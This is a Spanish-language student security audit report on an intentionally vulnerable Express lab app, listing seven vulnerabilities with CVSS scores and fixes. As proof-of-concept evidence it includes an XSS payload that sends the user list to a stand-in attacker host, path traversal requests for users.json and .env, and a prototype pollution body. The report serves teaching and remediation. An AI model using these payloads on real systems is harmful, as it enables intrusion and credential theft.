# 🔐 Reporte Técnico de Auditoría de Seguridad

**Proyecto:** Secure Audit Lab
**Materia:** Desarrollo de Software Seguro
**Universidad de Colima — Facultad de Telemática**
**Auditor:** Eduardo (chatgpecito.jpam@gmail.com)
**Fecha:** 2026-05-07
**Versión analizada:** 1.0.0

---

## 1. Resumen Ejecutivo

Se auditó el código fuente de la aplicación Express `secure-audit-lab` (`server.js`, `public/app.js`, `data/users.json`). Se identificaron **7 vulnerabilidades intencionales** mapeadas a OWASP Top 10 2021 y CWE Top 25. El nivel de riesgo agregado es **CRÍTICO**: la combinación de exposición de credenciales en texto plano, ausencia de autenticación en endpoints administrativos y XSS reflejado permite la toma completa de cualquier cuenta y la lectura arbitraria de archivos del sistema.

| Severidad | Cantidad |
|-----------|----------|
| Crítica   | 3        |
| Alta      | 3        |
| Media     | 1        |
| **Total** | **7**    |

---

## 2. Inventario de Vulnerabilidades

### V1 — Bypass de autenticación / Inyección lógica
- **Ubicación:** `server.js:70-85` (`GET /login`)
- **CWE:** CWE-1023 (Incomplete Comparison), CWE-287 (Improper Authentication), CWE-598 (Sensitive Info in Query String)
- **OWASP:** A07:2021 — Identification and Authentication Failures
- **CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` → **9.1 (Crítica)**

**Evidencia (request):**
```
GET /login?username=admin&password=123456
```

**Código vulnerable:**
```javascript
const user = users.find(u => u.username == username && u.password == password);
```

**Problemas:**
1. Comparación con `==` (coerción de tipos) en lugar de `===`.
2. Credenciales transmitidas por *query string* → quedan en `connections.log`, historial del navegador, cabecera `Referer`, cachés intermedias.
3. Contraseñas comparadas en texto plano (no hay hash).
4. `logActivity('LOGIN_ATTEMPT', { username, password })` en `server.js:73` registra la contraseña en `activity.log`.

**Impacto:** compromiso total de cualquier cuenta. Las contraseñas quedan persistidas en disco en logs sin cifrar.

---

### V2 — Exposición masiva de credenciales (Information Disclosure)
- **Ubicación:** `server.js:96-99` (`GET /users`)
- **CWE:** CWE-200 (Exposure of Sensitive Information), CWE-256 (Plaintext Storage of Password)
- **OWASP:** A01:2021 — Broken Access Control, A02:2021 — Cryptographic Failures
- **CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` → **7.5 (Alta)**

**Evidencia (response):**
```json
[
  { "username": "admin", "password": "123456" },
  { "username": "user",  "password": "password" },
  { "username": "test",  "password": "test123" }
]
```

**Código vulnerable:**
```javascript
app.get('/users', (req, res) => { res.json(users); });
```

**Impacto:** un atacante anónimo descarga toda la base de credenciales. Combinado con V1 → toma instantánea de cuentas.

---

### V3 — Escritura insegura en archivo (Data Integrity / Injection)
- **Ubicación:** `server.js:111-120` (`POST /save`)
- **CWE:** CWE-20 (Improper Input Validation), CWE-502 (Deserialization), CWE-22 (Path Traversal indirecto)
- **OWASP:** A03:2021 — Injection, A08:2021 — Software and Data Integrity Failures
- **CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` → **8.6 (Alta)**

**Evidencia:**
```
POST /save  Content-Type: application/json
{"username":"hacker","password":"x","__proto__":{"isAdmin":true}}
```

**Código vulnerable:**
```javascript
fs.appendFileSync('./data/users.json', JSON.stringify(data));
```

**Problemas:**
1. `appendFileSync` sobre un JSON existente produce texto inválido (`[...]{...}`), corrompiendo el almacenamiento.
2. Ningún esquema de validación → cualquier propiedad arbitraria pasa.
3. Sin autenticación.
4. Posible *prototype pollution* si el objeto se reutiliza.

---

### V4 — Exposición de stack trace
- **Ubicación:** `server.js:131-134` y `server.js:176-185` (handler de errores)
- **CWE:** CWE-209 (Information Exposure Through Error Message), CWE-754
- **OWASP:** A04:2021 — Insecure Design, A09:2021 — Security Logging Failures
- **CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` → **5.3 (Media)**

**Evidencia (response a `GET /error`):**
```json
{ "error": "Error interno del servidor", "stack": "Error: ...\n at /app/server.js:133:11\n ..." }
```

**Impacto:** *fingerprinting* del servidor, rutas absolutas, librerías y versiones expuestas → facilita explotación de otras vulnerabilidades.

---

### V5 — XSS reflejado (DOM-based)
- **Ubicación:** `public/app.js:25`
- **CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **OWASP:** A03:2021 — Injection
- **CVSS 3.1:** `AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:L/A:N` → **8.2 (Alta)**

**Evidencia (PoC):**
```
Usuario: <img src=x onerror="fetch('/users').then(r=>r.json()).then(d=>fetch('https://attacker.tld/?d='+btoa(JSON.stringify(d))))">
```
La respuesta del backend (`Bienvenido <img …>`) se inserta vía `innerHTML` y ejecuta el `onerror`.

**Código vulnerable:**
```javascript
document.getElementById('output').innerHTML = data;
```

**Impacto:** robo de cookies/sesión, exfiltración del listado completo de usuarios, defacement, *keylogging* del formulario de login.

---

### V6 — Endpoint administrativo sin autenticación
- **Ubicación:** `server.js:162-171` (`GET /admin/stats`)
- **CWE:** CWE-306 (Missing Authentication for Critical Function), CWE-862 (Missing Authorization)
- **OWASP:** A01:2021 — Broken Access Control
- **CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` → **7.5 (Alta)**

**Evidencia:**
```
GET /admin/stats → 200 OK
{ "totalUsers": 3, "users": [{...passwords en texto plano...}], "uptime": 1234 }
```

**Impacto:** duplica la fuga de V2 + revela `process.uptime()` y hora del servidor (útil para timing attacks). Sin token, sin rol, sin IP whitelist.

---

### V7 — Path Traversal en lectura de logs
- **Ubicación:** `server.js:143-153` (`GET /logs/:file`)
- **CWE:** CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **OWASP:** A01:2021 — Broken Access Control
- **CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` → **7.5 (Alta)**

**Evidencia (PoC):**
```
GET /logs/..%2F..%2Fdata%2Fusers.json   → contenido de users.json
GET /logs/..%2F..%2F.env                → variables de entorno (si existieran)
```

`path.join(logsDir, file)` no detecta `..`. Express decodifica `%2F` antes de `req.params`.

**Impacto:** lectura arbitraria de cualquier archivo legible por el proceso Node.

---

## 3. Hallazgos secundarios (no documentados originalmente)

| ID  | Hallazgo | Ubicación | Severidad |
|-----|----------|-----------|-----------|
| H1  | Contraseñas en texto plano en `users.json` | `data/users.json` | Crítica |
| H2  | Credenciales registradas en `activity.log` | `server.js:73` | Alta |
| H3  | Log injection vía cabecera `User-Agent` | `server.js:36-41` | Baja |
| H4  | Sin cabeceras de seguridad (`helmet`) | `server.js:14-16` | Media |
| H5  | Sin CSRF token en `POST /save` | `server.js:111` | Media |
| H6  | Sin *rate limiting* en `/login` | `server.js:70` | Media |
| H7  | `body-parser` sin límite de tamaño → riesgo DoS | `server.js:15` | Baja |

---

## 4. Plan de Acción Priorizado

| Prioridad | Acción | Vulns | Esfuerzo |
|-----------|--------|-------|----------|
| **P0**    | Hashear contraseñas con `bcrypt` (cost ≥ 12), migrar `users.json` | V1, V2, V6, H1 | 2 h |
| **P0**    | Mover `/login` a `POST` con body, eliminar logging de password | V1, H2 | 1 h |
| **P0**    | Sanitizar parámetro `:file` con whitelist + `path.resolve` | V7 | 30 min |
| **P0**    | Reemplazar `innerHTML` por `textContent` o DOMPurify | V5 | 15 min |
| **P1**    | Middleware de autenticación JWT para `/admin/*` y `/users` | V2, V6 | 2 h |
| **P1**    | Validar `POST /save` con `zod` o `joi`; usar `writeFileSync` con array completo | V3 | 1 h |
| **P1**    | Handler de errores que oculte `stack` salvo en `NODE_ENV=development` | V4 | 30 min |
| **P2**    | Añadir `helmet`, `express-rate-limit`, CSRF, `body-parser` con `limit:'10kb'` | H3-H7 | 1 h |
| **P2**    | Configurar ESLint con `eslint-plugin-security` y CI gate | — | 1 h |

---

## 5. Código Corregido

Implementación segura entregada en el directorio `secure/`:
- `secure/server.js` — backend con bcrypt, JWT, validación, helmet, rate-limit, manejo seguro de errores y path traversal mitigado.
- `secure/app.js` — frontend sin XSS (`textContent` + DOMPurify) y `POST /login` con cuerpo JSON.
- `secure/users.json` — credenciales hasheadas con bcrypt cost 12.
- `secure/.env.example` — plantilla de variables sensibles (`JWT_SECRET`).

---

## 6. Mapeo OWASP Top 10 2021

| Vuln | A01 | A02 | A03 | A04 | A05 | A07 | A08 | A09 |
|------|-----|-----|-----|-----|-----|-----|-----|-----|
| V1   |     | ✓   |     |     |     | ✓   |     | ✓   |
| V2   | ✓   | ✓   |     |     |     |     |     |     |
| V3   |     |     | ✓   |     |     |     | ✓   |     |
| V4   |     |     |     | ✓   |     |     |     | ✓   |
| V5   |     |     | ✓   |     |     |     |     |     |
| V6   | ✓   |     |     |     |     |     |     |     |
| V7   | ✓   |     |     |     |     |     |     |     |

---

## 7. Referencias

- OWASP Top 10 2021 — <https://owasp.org/Top10/>
- CWE Top 25 2024 — <https://cwe.mitre.org/top25/>
- NIST SP 800-63B (autenticación)
- bcrypt — <https://www.npmjs.com/package/bcrypt>
- helmet — <https://helmetjs.github.io/>

---

**Conclusión:** la aplicación en su estado actual es completamente comprometible por un atacante anónimo en menos de 5 minutos. La versión corregida en `secure/` neutraliza las 7 vulnerabilidades intencionales y los 7 hallazgos secundarios manteniendo la funcionalidad equivalente.
